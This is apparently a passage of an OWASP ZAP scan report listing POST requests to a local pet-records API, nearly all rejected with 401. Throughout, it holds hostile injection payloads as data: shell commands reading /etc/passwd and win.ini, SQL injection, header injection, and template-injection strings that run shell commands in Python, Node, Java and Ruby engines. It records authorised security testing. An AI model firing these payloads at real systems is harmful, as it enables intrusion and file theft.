  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("Set-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("URL='http://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\"+response.write(886,480*575,332)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("any?\nSet-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("any?\r\nSet-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("any?\r\nSet-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("any\nSet-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("any\r\nSet-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("any\r\nSet-cookie: Tamper=177520f2-9235-4561-baa3-a154681c83f3\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("http://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("https://3274445843005029007%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("https://3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("https://3274445843005029007.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("https://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("oFDJAPfZjynIUXUONkiQsQgqySYxQCYDuGpJgZXFFcSXoaMlsGqxbuaqFGHgOpitcmUFDRrPPaEXZeIULxLhBwaXLLoGidtsKhVMlQcFIQwMPrvJRbWccApVaNPCsHfQVATqPeGLeWFbduNXmvBDNLdrrMUMIuRXYcnlqSPgwEjrkqJwoulolQjiAfRuPpynamrtpmRCogJSMmlNBCdSCOhpVPCKdiNYCdMVaBeQMRDeniIrxFrwCciMZCLTcJCtnRAPvfxrPpoBHSugpIvKODSPvwCeRuqtdYEjkMdFIonoWbTFLkYuMpfxCbNFZqGpgUwGKqjMxYQRHotDbWGhXwXpluhNKeWlonJrLuEIKJWIgLOGxIJoLKMeJrWrxdRSnERIIXAvwbktObcNjkbuSimxLoXKHhFwYMjoQxwQQKqOPHxnlgGqHShUcKZwVnjikBKiNbcvGuHCwZAATSHuNFAySObgYOkCPuXyWWsGiuYEZwSGixkoTXBAobNmDRy)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("response.write(886,480*575,332)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj 6769*9591 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj#set($x=9210*3385)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj#{8664*5933}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj${2876*6906}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj<%=7969*8559%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj<p th:text=\"${8099*2415}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{#2395*6501}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{6892*1258}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{@3920*4703}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{@math key=\"1557\" method=\"multiply\" operand=\"5754\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{{46640|add:77690}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{{7927*1375}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{{=5658*8257}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("zj{{print \"4895\" \"7254\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/dewormings/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/dewormings/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("5;URL='https://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("5;URL='https://3274445843005029007.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
